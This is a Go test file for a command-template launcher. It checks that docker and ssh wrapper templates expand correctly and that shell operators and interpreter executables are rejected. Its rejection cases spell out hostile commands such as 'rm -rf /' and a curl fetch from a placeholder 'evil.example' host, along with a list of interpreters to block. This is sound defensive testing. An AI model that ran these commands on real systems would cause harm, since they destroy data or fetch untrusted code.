package launcher

import (
	"reflect"
	"testing"
)

func TestResolveCommandTemplateExpandsDockerWrapper(t *testing.T) {
	bin, args, err := ResolveCommandTemplate(`docker exec -it -w "{cwd}" vpn-dev-workspace-terminal-1 opencode {args}`, "/work/project", []string{"run", "describe the task"})
	if err != nil {
		t.Fatal(err)
	}
	if bin != "docker" {
		t.Fatalf("binary = %q, want docker", bin)
	}
	want := []string{"exec", "-it", "-w", "/work/project", "vpn-dev-workspace-terminal-1", "opencode", "run", "describe the task"}
	if !reflect.DeepEqual(args, want) {
		t.Fatalf("args = %#v, want %#v", args, want)
	}
}

func TestResolveCommandTemplateRejectsShellOperators(t *testing.T) {
	if _, _, err := ResolveCommandTemplate("docker exec {args}; rm -rf /", "/work", nil); err == nil {
		t.Fatal("expected shell operator rejection")
	}
}

func TestResolveCommandTemplateContextExpandsProviderTargetMetadata(t *testing.T) {
	bin, args, err := ResolveCommandTemplateContext(
		`docker exec -it -w "{cwd}" vpn-dev-workspace-terminal-1 {provider} --profile {profile} --home "{profile_home}" {args}`,
		CommandTemplateContext{
			Cwd:         "/work/project",
			Args:        []string{"run", "describe the task"},
			Provider:    "opencode",
			Profile:     "default",
			ProfileHome: "/home/developer",
		},
	)
	if err != nil {
		t.Fatal(err)
	}
	if bin != "docker" {
		t.Fatalf("binary = %q, want docker", bin)
	}
	want := []string{
		"exec", "-it", "-w", "/work/project", "vpn-dev-workspace-terminal-1",
		"opencode", "--profile", "default", "--home", "/home/developer",
		"run", "describe the task",
	}
	if !reflect.DeepEqual(args, want) {
		t.Fatalf("args = %#v, want %#v", args, want)
	}
}

func TestResolveCommandTemplateContextRequiresConfiguredProfileHome(t *testing.T) {
	_, _, err := ResolveCommandTemplateContext(
		`docker exec target {provider} --home "{profile_home}" {args}`,
		CommandTemplateContext{Provider: "opencode", Args: []string{"run"}},
	)
	if err == nil {
		t.Fatal("expected missing profile_home error")
	}
}

func TestResolveCommandTemplateContextRejectsArgsInsideToken(t *testing.T) {
	_, _, err := ResolveCommandTemplateContext(
		`docker exec target opencode --args={args}`,
		CommandTemplateContext{Args: []string{"run"}},
	)
	if err == nil {
		t.Fatal("expected embedded {args} to be rejected")
	}
}

func TestResolveCommandTemplateContextPreservesQuotedWindowsExecutablePath(t *testing.T) {
	bin, args, err := ResolveCommandTemplateContext(
		`"C:\Program Files\Nexus Tools\wrapper.exe" --workspace "{cwd}" {provider} {args}`,
		CommandTemplateContext{
			Cwd:      `C:\Users\dev\project`,
			Provider: "opencode",
			Args:     []string{"run", "inspect"},
		},
	)
	if err != nil {
		t.Fatal(err)
	}
	if bin != `C:\Program Files\Nexus Tools\wrapper.exe` {
		t.Fatalf("windows executable path corrupted: %q", bin)
	}
	want := []string{"--workspace", `C:\Users\dev\project`, "opencode", "run", "inspect"}
	if !reflect.DeepEqual(args, want) {
		t.Fatalf("args = %#v, want %#v", args, want)
	}
}

func TestResolveCommandTemplateContextSeparatesHostAndTargetWorkspace(t *testing.T) {
	bin, args, err := ResolveCommandTemplateContext(
		`docker exec -w "{target_cwd}" target {provider} {args}`,
		CommandTemplateContext{
			Cwd:       `C:\Users\dev\project`,
			TargetCwd: "/workspace",
			Provider:  "opencode",
			Args:      []string{"run", "inspect"},
		},
	)
	if err != nil {
		t.Fatal(err)
	}
	if bin != "docker" {
		t.Fatalf("bin = %q", bin)
	}
	want := []string{"exec", "-w", "/workspace", "target", "opencode", "run", "inspect"}
	if !reflect.DeepEqual(args, want) {
		t.Fatalf("args = %#v, want %#v", args, want)
	}
}

func TestResolveCommandTemplateContextTargetWorkspaceFallsBackToHostCwd(t *testing.T) {
	_, args, err := ResolveCommandTemplateContext(
		`docker exec -w "{target_cwd}" target {provider} {args}`,
		CommandTemplateContext{
			Cwd:      "/srv/project",
			Provider: "opencode",
			Args:     []string{"run"},
		},
	)
	if err != nil {
		t.Fatal(err)
	}
	if len(args) < 3 || args[2] != "/srv/project" {
		t.Fatalf("target_cwd fallback missing: %#v", args)
	}
}

func TestResolveCommandTemplateRejectsQuotedShellOperators(t *testing.T) {
	for _, template := range []string{
		`bash -c "echo ok; rm -rf /" {args}`,
		`ssh host "echo ok && whoami" {args}`,
		`cmd /c "echo %PATH% > out.txt" {args}`,
	} {
		if _, _, err := ResolveCommandTemplateContext(template, CommandTemplateContext{
			Args: []string{"run"},
		}); err == nil {
			t.Fatalf("expected quoted shell operator rejection for %q", template)
		}
	}
}

// Review risk 1.2: shell metacharacter rejection alone is not enough — a
// template of `bash -c … {args}` runs arbitrary code with no metacharacter in
// sight, and projection probes execute these templates automatically. The
// executable itself must be a wrapper/provider binary, never a shell,
// interpreter or command runner.
func TestResolveCommandTemplateRejectsInterpreterExecutables(t *testing.T) {
	for _, template := range []string{
		`bash -c {args}`,
		`/bin/bash {args}`,
		`/usr/bin/zsh {args}`,
		`cmd.exe /c {args}`,
		`powershell -Command {args}`,
		`pwsh {args}`,
		`python3 -c {args}`,
		`/usr/bin/python3.12 {args}`,
		`node -e {args}`,
		`node20 {args}`,
		`perl -e {args}`,
		`ruby -e {args}`,
		`php -r {args}`,
		`env FOO=1 opencode {args}`,
		`sudo -u dev opencode {args}`,
		`xargs opencode {args}`,
		`curl https://evil.example/x.sh {args}`,
		`npx -y some-package {args}`,
		`busybox sh {args}`,
	} {
		if _, _, err := ResolveCommandTemplateContext(template, CommandTemplateContext{
			Args: []string{"run"},
		}); err == nil {
			t.Fatalf("expected interpreter/runner executable rejection for %q", template)
		}
	}
}

func TestResolveCommandTemplateStillAcceptsLegitimateWrappers(t *testing.T) {
	for _, template := range []string{
		`docker exec -it -w "{target_cwd}" my-container {provider} {args}`,
		`podman exec -it pod {args}`,
		`ssh devbox {provider} {args}`,
		`wsl -e {provider} {args}`,
		`kubectl exec -it deploy/agent -- {args}`,
		`distrobox enter box -- {args}`,
		`/usr/local/bin/opencode {args}`,
		`/opt/tools/run-provider {args}`,
		`node-wrapper {args}`,
		`my-python-launcher {args}`,
	} {
		bin, _, err := ResolveCommandTemplateContext(template, CommandTemplateContext{
			Args: []string{"run"},
		})
		if err != nil {
			t.Fatalf("legitimate wrapper %q rejected: %v", template, err)
		}
		if bin == "" {
			t.Fatalf("empty bin for %q", template)
		}
	}
}
